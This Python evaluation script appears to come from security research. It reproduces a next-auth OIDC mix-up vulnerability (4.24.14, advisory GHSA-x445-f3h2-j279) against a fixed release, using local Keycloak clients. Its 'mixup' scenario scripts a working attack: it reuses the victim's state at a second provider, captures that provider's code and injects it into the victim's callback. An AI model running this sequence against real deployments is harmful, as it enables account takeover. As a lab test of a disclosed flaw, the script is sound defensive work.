"""Unseen CVE 7: next-auth 4.24.14 (GHSA-x445-f3h2-j279) and 4.24.15 (fixed), unchanged (clients/nextauth), two OIDC
providers kc-a and kc-b (two Keycloak clients), state check only. Scenarios: conforming (provider kc-a); mixup: the
victim's browser starts a sign-in with kc-a (its authorization request is observed by the attacker); the attacker, in
another browser, authenticates at kc-b with an authorization request carrying the victim's kc-a state and stops at the
callback; the victim's browser opens the kc-b callback with the attacker's code and that state.
Prediction (PREDICTIONS.md, item 7): affected C20, C21 (+ C6); fixed C20; requirement C21.
Usage: python3 evaluation/nextauth_eval.py [--smoke] [--reuse]"""
import json, os, subprocess, sys, time, urllib.parse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import runner as R
RELEASES = ['4.24.14', '4.24.15']
SLUG, PORT = 'nextauth', 5050
CIDS = {'kc-a': 'msc-unseen-nextauth-a', 'kc-b': 'msc-unseen-nextauth-b'}
REDIRECTS = {p: f'http://localhost:5050/api/auth/callback/{p}' for p in CIDS}
BROWSER = os.path.join(R.ROOT, 'clients', 'nextauth', 'browser.py')

class Container:
    def __init__(self, name): self.name = name
    def terminate(self): subprocess.run(['docker', 'rm', '-f', self.name], capture_output=True)

def start(rel, d):
    name = 'msc-unseen-nextauth-run'
    subprocess.run(['docker', 'rm', '-f', name], capture_output=True)
    env = {'CLIENT_SECRET': R.setup_realm.ENV['RP_CLIENT_SECRET'], 'NEXTAUTH_SECRET': os.urandom(16).hex(), 'NEXTAUTH_URL': 'http://localhost:5050',
           'HTTP_PROXY': 'http://host.docker.internal:8082', 'http_proxy': 'http://host.docker.internal:8082', 'NO_PROXY': '', 'no_proxy': '',
           'NODE_USE_ENV_PROXY': '1', 'NEXT_TELEMETRY_DISABLED': '1'}
    a = ['docker', 'run', '-d', '--name', name, '-p', f'{PORT}:5050', '-v', os.path.join(R.ROOT, 'clients', 'nextauth', rel) + ':/app', '-w', '/app']
    for k, v in env.items(): a += ['-e', f'{k}={v}']
    subprocess.run(a + ['node:24-bookworm', 'npx', 'next', 'start', '-p', '5050'], capture_output=True)
    return Container(name)

def browser(*a, proxy=True):
    cmd = [R.DRIVER_PY, BROWSER] + (['--proxy', 'http://127.0.0.1:8081'] if proxy else []) + list(a)
    return subprocess.run(cmd, capture_output=True, text=True, timeout=180)

def run(name, rel, scenario):
    d = os.path.join(R.ROOT, R.RUNS, name); os.makedirs(d, exist_ok=True)
    for f in ('events.jsonl', 'idp-events.json', 'browser.log'):
        if os.path.exists(os.path.join(d, f)): os.remove(os.path.join(d, f))
    cfg = R.logger_config(name, PORT, '/api/auth/signin/kc-a', ['/api/auth/callback/kc-a', '/api/auth/callback/kc-b'])
    cfg['endpoints'] = [e for e in cfg['endpoints'] if not (e['actor'] == 'Client' and e['path'] == '/api/auth/signin/kc-a')]
    cfg['endpoints'].append({'actor': 'Client', 'host': 'localhost:5050', 'path': '/api/auth/signin/kc-a', 'methods': ['POST']})
    json.dump(cfg, open(os.path.join(d, 'config.json'), 'w'), indent=1)
    for p in (8081, 8082, PORT): R.kill_port(p)
    time.sleep(1)
    proxy = subprocess.Popen([R.JAVA, '-cp', R.JAR, 'eu.fbk.msclogger.StandaloneProxy', f'{R.RUNS}/{name}/config.json'], cwd=R.ROOT,
                             stdout=open(os.path.join(d, 'proxy.log'), 'w'), stderr=subprocess.STDOUT)
    c = start(rel, d); R.wait(PORT, tries=120); time.sleep(2)
    for cid in CIDS.values(): R.setup_realm.events(cid)
    if scenario == 'conforming':
        out = browser('conforming', 'kc-a'); log = out.stdout + out.stderr[-800:]
    else:
        jar = os.path.join(d, 'victim.cookies')
        v1 = browser('start', 'kc-a', jar); st = next((l.split(': ', 1)[1] for l in v1.stdout.splitlines() if l.startswith('state:')), '')
        auth_b = R.ISSUER + '/protocol/openid-connect/auth?' + urllib.parse.urlencode(
            {'client_id': CIDS['kc-b'], 'redirect_uri': REDIRECTS['kc-b'], 'response_type': 'code', 'scope': 'openid profile email', 'state': st})
        att = R.flow('--start', auth_b, '--callback-path', '/api/auth/callback/kc-b', '--capture-code', proxy=False)
        code = next((l.split(': ', 1)[1] for l in att.stdout.splitlines() if l.startswith('captured-code:')), '')
        for cid in CIDS.values(): R.setup_realm.events(cid)
        v2 = browser('deliver', '/api/auth/callback/kc-b?' + urllib.parse.urlencode({'code': code, 'state': st, 'iss': R.ISSUER}), jar)
        log = v1.stdout + f'attacker: {"code captured" if code else "CAPTURE FAILED"}\n' + v2.stdout + v2.stderr[-800:]
        os.remove(jar)
    open(os.path.join(d, 'browser.log'), 'w').write(log)
    time.sleep(1)
    json.dump(sum((R.setup_realm.events(cid) for cid in CIDS.values()), []), open(os.path.join(d, 'idp-events.json'), 'w'))
    open(os.path.join(d, 'client.log'), 'w').write(subprocess.run(['docker', 'logs', c.name], capture_output=True, text=True).stdout[-6000:] + subprocess.run(['docker', 'logs', c.name], capture_output=True, text=True).stderr[-6000:])
    c.terminate(); proxy.terminate()
    for p in (8081, 8082, PORT): R.kill_port(p)

R.check_frozen()
for p, cid in CIDS.items(): R.ensure_client(cid, [REDIRECTS[p]])
reps = 1 if '--smoke' in sys.argv else R.REPS
for rel in RELEASES:
    for sc in ('conforming', 'mixup'):
        for k in range(1, reps + 1):
            n = f'{SLUG}-{rel}-{sc}-{k}'
            if '--reuse' in sys.argv and os.path.exists(os.path.join(R.ROOT, R.RUNS, n, 'idp-events.json')): continue
            run(n, rel, sc)
strict, relaxed = R.models(SLUG, list(REDIRECTS.values()))
R.summarize(SLUG, RELEASES, ['conforming', 'mixup'], strict, relaxed, 'C21')
